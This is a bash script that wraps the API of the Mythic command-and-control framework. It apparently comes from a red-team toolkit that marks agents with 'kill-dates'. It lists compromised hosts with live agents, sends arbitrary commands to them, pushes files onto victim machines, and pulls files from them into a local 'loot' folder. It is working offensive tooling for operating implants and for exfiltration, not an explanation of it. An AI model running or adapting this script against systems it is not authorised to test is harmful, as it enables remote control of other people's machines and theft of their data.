#!/usr/bin/env bash
# mythic.sh — non-interactive Mythic REST/GraphQL wrapper.
#
#   export MYTHIC_URL=https://mythic.example:7443 MYTHIC_TOKEN=...
#   mythic.sh agents
#   mythic.sh use <agent>
#   mythic.sh task   [agent] -- <command> [params...]
#   mythic.sh upload <agent> <local> [remote-path]
#   mythic.sh download <agent> <remote-path>
#
# Agents are addressed by the local name `<host>-<yyyymmdd>`; a callback display
# ID also works. `task`/`upload`/`download` may omit the agent to use `use`.
#
# MYTHIC_INSECURE=0 verifies TLS (default 1: self-signed labs).
# C2_HOME (default ~/.cache/kudeta/c2) holds the name registry and current agent.
# C2_TTL_DAYS (default 7) is the kill-date promised for every new agent.
set -euo pipefail

C2_HOME="${C2_HOME:-${XDG_CACHE_HOME:-$HOME/.cache}/kudeta/c2}"
TTL_DAYS="${C2_TTL_DAYS:-7}"
LOOT="${MYTHIC_LOOT:-./loot}"
TASK_TIMEOUT="${MYTHIC_TASK_TIMEOUT:-180}"

usage() { awk 'NR > 1 && /^#/ { sub(/^# ?/, ""); print; next } NR > 1 { exit }' "$0"; }

die() { echo "mythic: $*" >&2; exit 1; }

case "${1:-help}" in
  -h|--help|help) usage; exit 0 ;;
  agents|use|task|upload|download) ;;
  *) die "unknown command '$1' (try: help)" ;;
esac

# --- prerequisites ----------------------------------------------------------
command -v curl >/dev/null 2>&1 || die "curl not found in PATH"
command -v jq >/dev/null 2>&1 || die "jq not found in PATH"
[ -n "${MYTHIC_URL:-}" ] || die "set MYTHIC_URL, e.g. https://mythic.example:7443"
[ -n "${MYTHIC_TOKEN:-}" ] || die "set MYTHIC_TOKEN (Mythic API token)"
MYTHIC_URL=${MYTHIC_URL%/}
MYTHIC_URL=${MYTHIC_URL%/graphql}
curl_opts=(-sS --max-time 120 -H "Authorization: Bearer $MYTHIC_TOKEN")
[ "${MYTHIC_INSECURE:-1}" = 0 ] || curl_opts+=(-k)

mkdir -p "$C2_HOME/names"
chmod 700 "$C2_HOME" 2>/dev/null || true

# --- transport --------------------------------------------------------------
graphql() {  # query on stdin; prints the `data` member or dies on GraphQL errors
  local body resp
  body=$(jq -Rs '{query: .}' < /dev/stdin)
  resp=$(curl "${curl_opts[@]}" -H 'Content-Type: application/json' \
    --data-binary "$body" "$MYTHIC_URL/graphql") || die "GraphQL transport failed"
  if jq -e '.errors' >/dev/null 2>&1 <<<"$resp"; then
    die "GraphQL: $(jq -r '[.errors[].message] | join("; ")' <<<"$resp")"
  fi
  printf '%s' "$resp" | jq -c '.data'
}

api() {  # api <path> [curl args...]; prints the JSON body
  local path=$1; shift
  local url="$MYTHIC_URL/api/v1.4/$path" resp
  resp=$(curl "${curl_opts[@]}" "$@" "$url") || die "request failed: $path"
  if [ "$(jq -r '.status // "success"' <<<"$resp" 2>/dev/null)" = error ]; then
    die "$(jq -r '.error // "unknown error"' <<<"$resp")"
  fi
  printf '%s' "$resp"
}

# --- agents -----------------------------------------------------------------
name_of() {  # display_id host -> local name, allocated on first sight
  local id=$1 host=$2 f name base i=2
  f="$C2_HOME/names/$id"
  if [ -s "$f" ]; then cut -f1 "$f"; return; fi
  name="$(printf '%s' "${host:-unknown}" | tr '[:upper:]' '[:lower:]' | sed -E 's/[^a-z0-9._]+/-/g; s/^-+|-+$//g; s/^$/unknown/')-$(date +%Y%m%d)"
  base=$name
  while grep -qx -- "$name" "$C2_HOME"/names/* 2>/dev/null; do name="$base-$i"; i=$((i+1)); done
  printf '%s\n' "$name" > "$f"
  printf '%s\n' "$name"
}

kill_date() {
  local f="$C2_HOME/names/$1" born
  born=$(stat -c %Y "$f" 2>/dev/null || date +%s)
  date -d "@$((born + TTL_DAYS * 86400))" +%Y-%m-%d
}

agent_rows() {  # `<display_id><TAB><host><TAB><user>...` for active callbacks
  graphql <<'Q' | jq -r '(.callback // [])[] | [.display_id, .host, .user, .os, .architecture, .pid, .last_checkin] | @tsv'
    query {
      callback(where: {active: {_eq: true}}, order_by: {display_id: asc}) {
        display_id host user os architecture pid last_checkin
      }
    }
Q
}

resolve() {  # name or display id -> `<display_id><TAB><name>`
  local want=$1 f id name
  [ -n "$want" ] || die "agent required (see: mythic.sh agents)"
  if [ -f "$C2_HOME/names/$want" ]; then
    printf '%s\t%s\n' "$want" "$(cut -f1 "$C2_HOME/names/$want")"; return
  fi
  for f in "$C2_HOME"/names/*; do
    [ -e "$f" ] || continue
    if [ "$(cat "$f")" = "$want" ]; then
      printf '%s\t%s\n' "$(basename "$f")" "$want"; return
    fi
  done
  local rows
  rows=$(agent_rows) || exit 1
  id=$(awk -F'\t' -v w="$want" '$1 == w { print $1; exit }' <<<"$rows")
  [ -n "$id" ] || die "no active agent matches '$want'"
  printf '%s\t%s\n' "$id" "$(name_of "$id" "$(awk -F'\t' -v i="$id" '$1 == i { print $2 }' <<<"$rows")")"
}

current() {
  local f="$C2_HOME/current"
  [ -s "$f" ] || die "no current agent; pass one or run: mythic.sh use <agent>"
  cut -f1,2 "$f"
}

# Resolve into picked_id / picked_name, aborting with the resolver's message.
pick() {
  local res
  res=$(resolve "${1:-}") || exit 1
  IFS=$'\t' read -r picked_id picked_name <<<"$res"
  [ -n "$picked_id" ] || exit 1
}

# --- tasking ----------------------------------------------------------------
# create_task <display_id> <command> <params> [file-uuid...]; prints the DB task id
create_task() {
  local id=$1 command=$2 params=$3; shift 3
  local body resp
  body=$(jq -cn --argjson id "$id" --arg c "$command" --arg p "$params" \
    '{input: {callback_id: $id, command: $c, params: $p, files: $ARGS.positional}}' --args "$@")
  resp=$(api create_task_webhook -H 'Content-Type: application/json' --data-binary "$body")
  [ "$(jq -r .status <<<"$resp")" = success ] || die "task rejected: $(jq -r .error <<<"$resp")"
  jq -r '.id' <<<"$resp"
}

# wait_task <db task id>: prints stdout/stderr, fails on agent error or timeout
wait_task() {
  local id=$1 deadline=$((SECONDS + TASK_TIMEOUT)) out status
  while :; do
    out=$(printf 'query($id: Int!) { task_by_pk(id: $id) { status completed stdout stderr } }' |
      jq -Rs --argjson id "$id" '{query: ., variables: {id: $id}}' | curl "${curl_opts[@]}" \
        -H 'Content-Type: application/json' --data-binary @- "$MYTHIC_URL/graphql") || die "poll failed"
    if jq -e '.errors' >/dev/null 2>&1 <<<"$out"; then
      die "poll: $(jq -r '[.errors[].message] | join("; ")' <<<"$out")"
    fi
    status=$(jq -r '.data.task_by_pk.status // empty' <<<"$out")
    if [ "$(jq -r '.data.task_by_pk.completed' <<<"$out")" = true ] || [ "$status" = processed ]; then
      jq -r '.data.task_by_pk.stdout // empty' <<<"$out"
      jq -r '.data.task_by_pk.stderr // empty' <<<"$out"
      [ "$status" = error ] && return 1
      return 0
    fi
    [ "$SECONDS" -lt "$deadline" ] || die "task $id not completed in ${TASK_TIMEOUT}s"
    sleep 2
  done
}

# --- commands ---------------------------------------------------------------
cmd_agents() {
  local rows id host user os arch pid last name
  rows=$(agent_rows) || exit 1
  if [ -z "$rows" ]; then echo "no active agents"; return 0; fi
  printf 'NAME\tID\tUSER@HOST\tOS/ARCH\tPID\tLAST\tKILL-BY\n'
  while IFS=$'\t' read -r id host user os arch pid last; do
    [ -n "$id" ] || continue
    name=$(name_of "$id" "$host")
    printf '%s\t%s\t%s@%s\t%s\t%s\t%s\t%s\n' \
      "$name" "$id" "${user:-?}" "${host:-?}" "${os:-?}/${arch:-?}" "${pid:-?}" "${last:-?}" "$(kill_date "$id")"
  done <<<"$rows" | column -t -s $'\t'
  local kd
  while IFS=$'\t' read -r id _; do
    [ -n "$id" ] || continue
    kd=$(kill_date "$id")
    if [[ "$kd" < "$(date +%Y-%m-%d)" ]]; then
      echo "overdue: $(cat "$C2_HOME/names/$id") ($id) was due $kd" >&2
    fi
  done <<<"$rows"
  return 0
}

cmd_use() {
  local id name
  pick "${1:-}"; id=$picked_id name=$picked_name
  printf '%s\t%s\n' "$id" "$name" > "$C2_HOME/current"
  echo "current: $name ($id)"
  echo "kill by $(kill_date "$id")  ->  kill the agent from the Mythic UI"
}

cmd_task() {
  local target="" t id name command params
  t=$(current 2>/dev/null || true)
  if [ $# -gt 0 ] && [ "$1" != "--" ]; then target=$1; else target=${t%%$'\t'*}; fi
  [ $# -gt 0 ] && [ "$1" != "--" ] && shift
  [ "${1:-}" = "--" ] && shift
  [ $# -gt 0 ] || die "usage: mythic.sh task [agent] -- <command> [params...]"
  pick "$target"; id=$picked_id name=$picked_name
  command=$1; shift
  params=$*
  local task_id
  task_id=$(create_task "$id" "$command" "$params")
  echo "task $task_id -> $name ($id): $command $params" >&2
  wait_task "$task_id"
}

cmd_upload() {
  local target=${1:-} local=${2:-} remote=${3:-} id name resp uuid
  [ -n "$target" ] && [ -n "$local" ] || die "usage: mythic.sh upload <agent> <local> [remote-path]"
  [ -r "$local" ] || die "cannot read $local"
  pick "$target"; id=$picked_id name=$picked_name
  resp=$(api task_upload_file_webhook -F "file=@$local")
  uuid=$(jq -r '.agent_file_id // empty' <<<"$resp")
  [ -n "$uuid" ] || die "upload rejected"
  local task_id
  task_id=$(create_task "$id" upload "${remote:-$(basename "$local")}" "$uuid")
  wait_task "$task_id" >/dev/null
  echo "uploaded: $local -> $name:${remote:-$(basename "$local")} (task $task_id)"
}

cmd_download() {
  local target=${1:-} remote=${2:-} id name task_id
  [ -n "$target" ] && [ -n "$remote" ] || die "usage: mythic.sh download <agent> <remote-path>"
  pick "$target"; id=$picked_id name=$picked_name
  task_id=$(create_task "$id" download "$remote")
  wait_task "$task_id" >/dev/null
  local meta uuid fname host dir out
  meta=$(printf 'query($id: Int!) { filemeta(where: {task_id: {_eq: $id}}) { agent_file_id filename size } }' |
    jq -Rs --argjson id "$task_id" '{query: ., variables: {id: $id}}' | curl "${curl_opts[@]}" \
      -H 'Content-Type: application/json' --data-binary @- "$MYTHIC_URL/graphql")
  uuid=$(jq -r '.data.filemeta[0].agent_file_id // empty' <<<"$meta")
  [ -n "$uuid" ] || die "task $task_id produced no file"
  fname=$(jq -r '.data.filemeta[0].filename // "download.bin"' <<<"$meta")
  fname=$(basename -- "$fname")
  host=${name%-*}
  dir="$LOOT/$host"
  mkdir -p "$dir"
  out="$dir/$fname"
  curl "${curl_opts[@]}" -o "$out" -D /dev/null "$MYTHIC_URL/api/v1.4/files/download/$uuid" || die "download failed"
  [ -s "$out" ] || die "empty file for $uuid"
  echo "$out"
  sha256sum "$out"
}

case "$1" in
  agents) cmd_agents ;;
  use) shift; cmd_use "$@" ;;
  task) shift; cmd_task "$@" ;;
  upload) shift; cmd_upload "$@" ;;
  download) shift; cmd_download "$@" ;;
esac
